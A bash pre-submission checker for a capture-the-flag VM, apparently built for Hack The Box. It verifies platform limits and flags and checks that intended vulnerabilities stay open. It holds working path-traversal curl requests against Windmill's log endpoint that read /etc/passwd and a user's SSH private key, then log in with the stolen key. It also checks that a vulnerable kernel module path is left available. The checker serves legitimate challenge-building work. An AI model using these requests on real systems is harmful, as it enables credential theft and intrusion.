#!/usr/bin/env bash
# Windfall — pre-submission verification (run on the VM, as root, after the reboot
# that follows 'make harden'). One FAIL means the image is not ready.
#
# Every HTTP check goes through HAProxy on :80 with the real Host header, i.e. the
# same interface a player uses — not straight to Windmill on loopback.

set -uo pipefail
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib/common.sh
. "$SCRIPT_DIR/lib/common.sh"
set +e

PASS=0; FAILED=0; FAILS=()
sect() { echo -e "\n${CYAN}── $1 ─────────────────────────────${NC}"; }
chk()  { local d="$1"; shift
         if "$@" &>/dev/null; then echo -e " ${GREEN}PASS${NC}  $d"; PASS=$((PASS+1))
         else echo -e " ${RED}FAIL${NC}  $d"; FAILED=$((FAILED+1)); FAILS+=("$d"); fi; }
note() { echo -e " ${YELLOW}NOTE${NC}  $1"; }

DEV="$DEV_USER"; DEV_HOME="/home/$DEV"
BASE="http://127.0.0.1"
# Windmill's log dir is /tmp/windmill/logs (3 levels), so >= 3 "../" reach /. HAProxy
# forwards the path untouched, so any depth works; 4 is used for the main checks and
# 6 (the public tools' hard-coded depth) has its own check below (QA-05).
UP='..%2f..%2f..%2f..%2f'
LOGF="$BASE/api/w/$WM_WORKSPACE/jobs_u/get_log_file"
enc() { sed 's#^/##; s#/#%2f#g' <<< "$1"; }
# read_ok PATH  -> succeeds if the traversal returns 200 with a non-empty body
read_ok() { local f; f="$(mktemp)"
            [[ "$(curl -s -H "Host: $BOX_FQDN" -o "$f" -w '%{http_code}' "$LOGF/$UP$(enc "$1")")" == 200 && -s "$f" ]]
            local r=$?; rm -f "$f"; return $r; }
# cant_read PATH -> succeeds only if the traversal WORKS (control) but PATH is refused.
# Without the control, a dead Windmill would make every "cannot read" check pass.
cant_read() { read_ok /etc/passwd && ! read_ok "$1"; }
export -f read_ok enc cant_read; export UP LOGF BASE BOX_FQDN

sect "Platform requirements"
chk "OS is Ubuntu 24.04"                     bash -c '. /etc/os-release; [[ $ID == ubuntu && $VERSION_ID == 24.04 ]]'
chk "hostname is exactly '$BOX_NAME'"        bash -c "[[ \$(hostname) == $BOX_NAME ]]"
chk "$BOX_FQDN resolves locally"             getent hosts "$BOX_FQDN"
# Host key .pub files are world-readable; their comment must not carry the hostname
# the OS was installed under (it was the public exploit's name on this build).
chk "SSH host keys labelled root@$BOX_NAME"  \
    bash -c "for k in /etc/ssh/ssh_host_*_key.pub; do [[ \$(awk '{print \$NF}' \"\$k\") == root@$BOX_NAME ]] || exit 1; done"
chk "locale is en_US.UTF-8"                  grep -q 'LANG=en_US.UTF-8' /etc/default/locale
chk "timezone is UTC"                        bash -c '[[ $(timedatectl show -p Timezone --value) == UTC ]]'
chk "root filesystem used < 15 GB"           bash -c '[[ $(df --output=used -BG / | tail -1 | tr -dc 0-9) -lt 15 ]]'
# HTB limits the HARD DISK ("HDD size is no more than 20 GB"), not the root
# filesystem. Ubuntu's default LVM layout gives / only part of the disk (10 GB of 15
# here), so a filesystem check would pass a 40 GB disk. Sum every block device of
# type "disk" (CD-ROMs excluded). 20 GiB, which is what hypervisors call "20 GB".
chk "virtual disk(s) total <= 20 GiB (HTB HDD limit)" \
    bash -c '[[ $(lsblk -bdno SIZE,TYPE | awk "\$2==\"disk\"{s+=\$1} END{print s+0}") -le 21474836480 ]]'
chk "RAM visible to the OS <= 2 GB"          bash -c '[[ $(awk "/MemTotal/{print \$2}" /proc/meminfo) -le 2097152 ]]'
chk "vCPUs <= 2"                             bash -c '[[ $(nproc) -le 2 ]]'
chk "netplan removed"                        bash -c '[[ ! -e /etc/netplan ]] && ! dpkg -s netplan.io'
chk "/etc/network/interfaces uses eth0"      grep -q '^iface eth0 inet dhcp' /etc/network/interfaces
chk "a DHCP client for ifupdown is installed"  command -v dhclient
chk "eth0 exists and has an IPv4 address"    bash -c 'ip -4 -o addr show dev eth0 | grep -q inet'
chk "cloud-init not active"                  bash -c '! dpkg -s cloud-init || [[ -e /etc/cloud/cloud-init.disabled ]]'

sect "Flags"
chk "user.txt is 32 lowercase hex"           grep -Eqx '[0-9a-f]{32}' "$DEV_HOME/user.txt"
chk "root.txt is 32 lowercase hex"           grep -Eqx '[0-9a-f]{32}' /root/root.txt
chk "user.txt owned root:$DEV (HTB must)"    bash -c "[[ \$(stat -c '%U:%G' $DEV_HOME/user.txt) == root:$DEV ]]"
chk "user.txt mode $USER_FLAG_MODE"          bash -c "[[ \$(stat -c '%a' $DEV_HOME/user.txt) == $USER_FLAG_MODE ]]"
chk "root.txt owned root:root (HTB must)"    bash -c "[[ \$(stat -c '%U:%G' /root/root.txt) == root:root ]]"
chk "root.txt mode $ROOT_FLAG_MODE"          bash -c "[[ \$(stat -c '%a' /root/root.txt) == $ROOT_FLAG_MODE ]]"
chk "developer can read user.txt"            sudo -u "$DEV" cat "$DEV_HOME/user.txt"
chk "flags differ"                           bash -c "[[ \$(cat $DEV_HOME/user.txt) != \$(cat /root/root.txt) ]]"

sect "Services and exposure"
for s in haproxy windmill postgresql ssh; do chk "$s active and enabled" bash -c "systemctl is-active --quiet $s && systemctl is-enabled --quiet $s"; done
chk "windmill runs as '$WM_USER'"            bash -c "[[ \$(systemctl show windmill -p User --value) == $WM_USER ]]"
chk "external TCP listeners are exactly 22,80" \
    bash -c "[[ \$(ss -tlnH | awk '{print \$4}' | grep -Ev '^(127\.|\[::1\]|\[::ffff:127\.)' | sed 's/.*://' | sort -un | tr '\n' ,) == 22,80, ]]"
chk "no external UDP listeners (except DHCP client)" \
    bash -c "[[ -z \$(ss -ulnH | awk '{print \$4}' | grep -Ev '^(127\.|\[::1\]|.*:68$|.*:546$)') ]]"
chk "IP / unknown Host is redirected to $BOX_FQDN" \
    bash -c "curl -s -o /dev/null -D - $BASE/ | grep -qi '^location: http://$BOX_FQDN/'"
chk "$BOX_FQDN serves the Windmill UI"       bash -c "curl -sf -H 'Host: $BOX_FQDN' $BASE/ | grep -qi windmill"
chk "SSH: passwords disabled (effective)"    bash -c "sshd -T | grep -qx 'passwordauthentication no'"
chk "SSH: root login disabled (effective)"   bash -c "sshd -T | grep -qx 'permitrootlogin no'"

sect "Foothold (intended)"
chk "Windmill reports v$WM_VERSION"          bash -c "curl -sf -H 'Host: $BOX_FQDN' $BASE/api/version | grep -q '${WM_VERSION//./\\.}'"
chk "traversal reads /etc/passwd via the proxy"  bash -c "curl -sf -H 'Host: $BOX_FQDN' '$LOGF/${UP}etc%2fpasswd' | grep -q '^root:'"
chk "traversal reveals $DEV"                 bash -c "curl -sf -H 'Host: $BOX_FQDN' '$LOGF/${UP}etc%2fpasswd' | grep -q '^$DEV:'"
chk "literal ../ (no encoding) also works"     bash -c "curl -s --path-as-is -H 'Host: $BOX_FQDN' '$LOGF/../../../etc/passwd' | grep -q '^root:'"
chk "public-tool depth 6 (..%2F x6) works"     bash -c "curl -sf -H 'Host: $BOX_FQDN' '$LOGF/..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd' | grep -q '^root:'"
chk "nginx not installed (HAProxy is the front end)" bash -c '! dpkg -s nginx-common 2>/dev/null | grep -q "^Status: install ok installed"' 
chk "traversal reads $DEV id_rsa"            bash -c "curl -sf -H 'Host: $BOX_FQDN' '$LOGF/${UP}home%2f$DEV%2f.ssh%2fid_rsa' | grep -q 'PRIVATE KEY'"
chk "stolen key logs in over SSH"            bash -c "K=\$(mktemp); curl -sf -H 'Host: $BOX_FQDN' '$LOGF/${UP}home%2f$DEV%2f.ssh%2fid_rsa' > \$K; chmod 600 \$K; ssh -i \$K -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=10 $DEV@127.0.0.1 id | grep -q 'uid=.*($DEV)'; r=\$?; rm -f \$K; exit \$r"
chk "vendor default login rejected (4xx)"          bash -c "[[ \$(curl -s -o /dev/null -w '%{http_code}' -H 'Host: $BOX_FQDN' -X POST $BASE/api/auth/login -H 'Content-Type: application/json' -d '{\"email\":\"admin@windmill.dev\",\"password\":\"changeme\"}') =~ ^4 ]]"

sect "Step-skips through the file read (each MUST fail)"
chk "cannot read /root/root.txt"             bash -c "cant_read /root/root.txt"
chk "cannot read $DEV_HOME/user.txt"         bash -c "cant_read $DEV_HOME/user.txt"
chk "cannot read /etc/shadow"                bash -c "cant_read /etc/shadow"
chk "cannot read /proc/1/environ"            bash -c "cant_read /proc/1/environ"
chk "no SUPERADMIN_SECRET in Windmill env"   bash -c "P=\$(systemctl show windmill -p MainPID --value); [[ \$P -gt 0 ]] && ! grep -q SUPERADMIN_SECRET /etc/windmill.env && ! tr '\0' '\n' < /proc/\$P/environ | grep -q SUPERADMIN_SECRET"
# The foothold lets the player read this file, so it must look like an ops team's
# config and not like build output: no '#' commentary, no issue IDs (I-16).
chk "Windmill env has no build commentary"   bash -c "! grep -qE '^[[:space:]]*#|I-[0-9]{2}' /etc/windmill.env"
chk "shipped service/proxy/ssh configs have no build spoilers" \
    no_build_spoilers /etc/systemd/system/windmill.service /etc/haproxy/haproxy.cfg /etc/ssh/sshd_config.d/00-hardening.conf
chk "Windmill binds loopback only"           bash -c "grep -qx 'SERVER_BIND_ADDR=127.0.0.1' /etc/windmill.env && ss -ltnH | awk '{print \$4}' | grep -qx '127.0.0.1:${WM_PORT}'"
chk "PostgreSQL data dir unreadable"         bash -c "D=\$(sudo -u postgres psql -tAc 'SHOW data_directory'); [[ -f \$D/global/pg_control ]] && cant_read \$D/global/pg_control && ! sudo -u $WM_USER test -r \$D/global/pg_control"
chk "windmill cannot read postgres /proc"    bash -c "P=\$(pgrep -u postgres -o postgres) && ! sudo -u $WM_USER cat /proc/\$P/environ"

sect "Privilege escalation (intended)"
chk "running kernel is $TARGET_KERNEL"       bash -c "[[ \$(uname -r) == $TARGET_KERNEL ]]"
chk "exactly one kernel installed"           bash -c '[[ $(ls /boot/vmlinuz-* | wc -l) -eq 1 ]]'
chk "kernel + kmod/libkmod2 held"                     bash -c "apt-mark showhold | grep -qx linux-image-$TARGET_KERNEL && apt-mark showhold | grep -qx kmod && apt-mark showhold | grep -qx libkmod2"
chk "kmod is the pre-mitigation version"     bash -c "[[ \$(dpkg-query -W -f='\${Version}' kmod) == $KMOD_HOLD_VERSION ]]"
chk "algif_aead not blocked (effective cfg)" bash -c '! modprobe -c | grep -Eq "^(install|blacklist) algif_aead"'
chk "algif_aead module available"            modinfo algif_aead
chk "unattended upgrades off"                bash -c '! systemctl is-enabled --quiet unattended-upgrades 2>/dev/null && ! systemctl is-enabled --quiet apt-daily-upgrade.timer'
chk "/usr/bin/su is setuid root"             bash -c '[[ $(stat -c "%U %a" /usr/bin/su) == "root 4755" ]]'
chk "python3 available"                      command -v python3

sect "Unintended paths"
chk "no sudoers entry for $DEV"              bash -c "! sudo -l -U $DEV | grep -q 'may run'"
chk "$DEV holds no privileged group"         bash -c "! id -nG $DEV | tr ' ' '\n' | grep -Exq 'sudo|admin|adm|lxd|docker|disk|shadow|plugdev|staff'"
chk "SUID set matches the allowlist"         bash -c "[[ -z \$(comm -13 <(grep -v '^#' $SCRIPT_DIR/lib/suid-allowlist.txt | sort) <(find / -xdev -perm -4000 -type f 2>/dev/null | sort)) ]]"
chk "no file capabilities beyond ping/mtr-packet"       bash -c "[[ -z \$(getcap -r / 2>/dev/null | grep -Ev '^/usr/bin/(ping|mtr-packet) ') ]]"
chk "no world-writable files outside tmp"    bash -c "[[ -z \$(find / -xdev -type f -perm -0002 -not -path '/tmp/*' -not -path '/var/tmp/*' 2>/dev/null) ]]"
chk "no user crontabs"                       bash -c '[[ -z $(ls -A /var/spool/cron/crontabs 2>/dev/null) ]]'
chk "root-owned service files not writable"  bash -c "for f in /etc/systemd/system/windmill.service /etc/windmill.env /etc/haproxy/haproxy.cfg /usr/local/bin/windmill; do [[ \$(stat -c %U \$f) == root ]] && ! sudo -u $DEV test -w \$f || exit 1; done"
chk "sudo patched for CVE-2025-32463"        dpkg --compare-versions "$(dpkg-query -W -f='${Version}' sudo)" ge 1.9.15p5-3ubuntu5.24.04.1
chk "OpenSSH patched for CVE-2024-6387"      dpkg --compare-versions "$(dpkg-query -W -f='${Version}' openssh-server)" ge 1:9.6p1-3ubuntu13.3
chk "snapd not installed"                    bash -c '! dpkg -s snapd'
# I-17: /var/crash shipped 3777 and was walked by a root cron job; apport also
# redirects kernel.core_pattern to a root helper. Unnecessary surface on a
# challenge image, and enumeration flags it.
chk "apport not installed"                   bash -c '! dpkg -s apport && [[ ! -e /var/crash ]] && [[ ! -e /etc/cron.daily/apport ]]'
chk "no world-writable dir in cron paths"    bash -c "! find /etc/cron.daily /etc/cron.hourly /etc/cron.weekly -type f -exec grep -hoE '/(var|srv|tmp)/[a-zA-Z0-9_./-]+' {} + 2>/dev/null | sort -u | while read -r d; do [[ -d \$d ]] && [[ \$(stat -c %a \"\$d\") =~ [2367]\$ ]] && echo \"\$d\"; done | grep -q ."
chk "Docker / LXD not installed"             bash -c '! command -v docker && ! command -v lxc'
OPERATOR="${SUDO_USER:-}"
chk "no human accounts besides $DEV and the build operator '${OPERATOR:-none}'" \
    bash -c "[[ -z \$(awk -F: '\$3>=1000 && \$3<65534 {print \$1}' /etc/passwd | grep -vx -e '$DEV' -e '${OPERATOR:-__none__}') ]]"
chk "sudo group has no member besides the build operator" \
    bash -c "[[ -z \$(getent group sudo | cut -d: -f4 | tr ',' '\n' | grep -v '^\$' | grep -vx '${OPERATOR:-__none__}') ]]"
[[ -n "$OPERATOR" ]] && note "build operator '$OPERATOR' (sudo) is removed by 'make finalize' — never export before it"
chk "no planted hint/TODO files"             bash -c "! ls $DEV_HOME/notes.txt $DEV_HOME/TODO* 2>/dev/null | grep -q ."
if [[ "$ENABLE_PAGECACHE_HEAL" == "1" ]]; then
chk "page-cache heal timer active"           systemctl is-active --quiet pagecache-heal.timer
chk "heal script root-only"                  bash -c '[[ $(stat -c "%U %a" /root/cleanup) == "root 700" ]]'
chk "heal script runs cleanly"               systemctl start pagecache-heal.service
else
# H0.4 decided the timer is OFF (HTB gives each player their own instance, so the
# shared-instance self-heal is unnecessary surface). Assert it is really absent:
# with the flag off, nothing else here would notice a leftover unit or script from
# an earlier build, and /root/cleanup is exactly the kind of artefact a player
# should never find.
chk "page-cache heal timer absent (H0.4 = off)" \
    bash -c '[[ ! -e /etc/systemd/system/pagecache-heal.timer && ! -e /etc/systemd/system/pagecache-heal.service && ! -e /root/cleanup ]]'
chk "no pagecache-heal unit known to systemd" \
    bash -c '! systemctl list-unit-files --no-pager 2>/dev/null | grep -q pagecache-heal'
fi

sect "Image cleanliness (finalize repeats these)"
chk "root .bash_history -> /dev/null"        bash -c '[[ $(readlink /root/.bash_history) == /dev/null ]]'
chk "$DEV .bash_history -> /dev/null"        bash -c "[[ \$(readlink $DEV_HOME/.bash_history) == /dev/null ]]"
chk "history symlinks root-owned"            bash -c "[[ \$(stat -c %U /root/.bash_history) == root && \$(stat -c %U $DEV_HOME/.bash_history) == root ]]"
chk "root has no authorized_keys"            bash -c '[[ ! -s /root/.ssh/authorized_keys ]]'
chk "$DEV authorized_keys = its own key"     bash -c "diff -q $DEV_HOME/.ssh/authorized_keys $DEV_HOME/.ssh/id_rsa.pub"

echo ""
echo -e "${CYAN}Result: ${GREEN}${PASS} passed${NC} / ${RED}${FAILED} failed${NC}"
for f in "${FAILS[@]}"; do echo -e "   ${RED}✗${NC} $f"; done
echo ""
note "Not automatable here — confirm by hand (see qa/SUBMISSION-CHECKLIST.md):"
if [[ "${ENABLE_PAGECACHE_HEAL:-0}" == "1" ]]; then
    RESET_NOTE="After the root step: within ~60 s, a fresh login's \`su\` behaves normally again"
else
    RESET_NOTE="After the root step: reboot the VM; in a fresh login, \`su\` must prompt for a password again"
fi
cat << EOF
         - Root step end to end as developer on a fresh boot, twice
         - ${RESET_NOTE}
         - Windmill UI renders with the seeded jobs, schedule and one completed run
         - Hypervisor: 2 GB RAM, 2 vCPU, VMware Workstation or VirtualBox export
         - linpeas / lse as developer flag nothing beyond the intended issues
         - Full reboot keeps flags, services and the eth0 DHCP lease
EOF
[[ $FAILED -eq 0 ]]
